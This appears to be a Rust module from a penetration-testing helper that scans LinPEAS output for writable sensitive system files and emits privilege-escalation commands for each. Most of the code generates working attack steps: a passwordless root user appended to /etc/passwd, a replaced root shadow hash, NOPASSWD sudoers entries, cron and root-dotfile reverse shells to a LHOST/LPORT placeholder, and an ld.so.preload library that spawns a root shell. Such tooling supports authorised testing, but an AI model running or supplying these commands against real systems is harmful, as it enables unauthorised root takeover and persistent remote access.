//! Detect writable sensitive file findings from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

const SENSITIVE_FILES: [&str; 10] = [
    "/etc/passwd",
    "/etc/shadow",
    // more specific paths first (substring match picks the first entry)
    "/etc/sudoers.d",
    "/etc/sudoers",
    "/etc/crontab",
    "/etc/ld.so.preload",
    "/etc/ld.so.conf.d",
    "/etc/ld.so.conf",
    "/root/.bashrc",
    "/root/.profile",
];

fn perm_pattern_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"-[r-][w-][wx]-[r-][w-][wx]-[r-][w-][wx]-").unwrap())
}

/// Scan LinPEAS output for lines mentioning writable sensitive files.
pub fn parse_writable_files(section_text: &str) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    let re = perm_pattern_re();

    for raw_line in section_text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some(target) = SENSITIVE_FILES.iter().find(|f| line.contains(**f)) else {
            continue;
        };
        let lower = line.to_lowercase();
        let is_writable = line == *target
            || lower.contains("writable")
            || line.contains("rw-rw-rw")
            || line.contains("-rw-rw-")
            || re.is_match(line);
        if !is_writable {
            continue;
        }
        if !found.iter().any(|f| f == target) {
            found.push(target.to_string());
        }
    }
    found
}

pub fn generate_passwd_commands() -> Vec<String> {
    vec![
        "echo 'hacker::0:0:root:/root:/bin/bash' >> /etc/passwd".to_string(),
        "su hacker".to_string(),
        "openssl passwd -1 -salt xyz password123".to_string(),
        "echo 'hacker:$1$xyz$<PASTE_HASH_HERE>:0:0:root:/root:/bin/bash' >> /etc/passwd".to_string(),
        "su hacker".to_string(),
    ]
}

pub fn generate_shadow_commands() -> Vec<String> {
    vec![
        "grep root /etc/shadow".to_string(),
        "cp /etc/shadow /tmp/shadow.bak".to_string(),
        "python3 -c \"import crypt; print(crypt.crypt('password123', crypt.mksalt(crypt.METHOD_SHA512)))\""
            .to_string(),
        "# Copy the hash printed above, then run:".to_string(),
        "sed -i 's/^root:[^:]*/root:<PASTE_HASH_HERE>/' /etc/shadow".to_string(),
        "su root  # password: password123".to_string(),
    ]
}

pub fn generate_sudoers_commands() -> Vec<String> {
    vec![
        "echo 'ALL ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers".to_string(),
        "sudo /bin/bash".to_string(),
    ]
}

pub fn generate_crontab_commands() -> Vec<String> {
    vec![
        "echo '* * * * * root bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> /etc/crontab".to_string(),
    ]
}

pub fn generate_sudoers_d_commands() -> Vec<String> {
    vec![
        "echo 'ALL ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/zzz-readpeas".to_string(),
        "chmod 0440 /etc/sudoers.d/zzz-readpeas".to_string(),
        "sudo -i".to_string(),
    ]
}

pub fn generate_root_dotfile_commands(filepath: &str) -> Vec<String> {
    vec![
        format!("echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> {filepath}"),
        "# triggers when root opens an interactive shell / logs in".to_string(),
    ]
}

pub fn generate_ld_preload_commands() -> Vec<String> {
    vec![
        "echo '/tmp/evil.so' > /etc/ld.so.preload".to_string(),
        "# prerequisite: build /tmp/evil.so first (gcc -shared -fPIC -o /tmp/evil.so evil.c) with a constructor: __attribute__((constructor)) void init(){ setuid(0); system(\"/bin/sh\"); }".to_string(),
        "# then run any SUID binary (e.g. /usr/bin/su) — the loader runs evil.so as root".to_string(),
    ]
}

pub fn generate_ld_so_conf_commands() -> Vec<String> {
    vec![
        "echo '/tmp/evil_lib_dir' > /etc/ld.so.conf.d/evil.conf".to_string(),
        "ldconfig".to_string(),
        "# put a malicious libc.so.6 replacement in /tmp/evil_lib_dir and run a SUID binary".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_writable_files(section_text)
        .into_iter()
        .map(|filepath| {
            let commands = match filepath.as_str() {
                "/etc/passwd" => generate_passwd_commands(),
                "/etc/shadow" => generate_shadow_commands(),
                "/etc/sudoers" => generate_sudoers_commands(),
                "/etc/sudoers.d" => generate_sudoers_d_commands(),
                "/etc/crontab" => generate_crontab_commands(),
                "/etc/ld.so.preload" => generate_ld_preload_commands(),
                "/etc/ld.so.conf" | "/etc/ld.so.conf.d" => generate_ld_so_conf_commands(),
                "/root/.bashrc" | "/root/.profile" => generate_root_dotfile_commands(&filepath),
                _ => Vec::new(),
            };
            let verify = Some(format!("ls -l {filepath}"));
            Finding {
                file: Some(filepath.clone()),
                severity: "CRITICAL".to_string(),
                ftype: "writable_file".to_string(),
                commands,
                verify,
                ..Default::default()
            }
        })
        .collect()
}
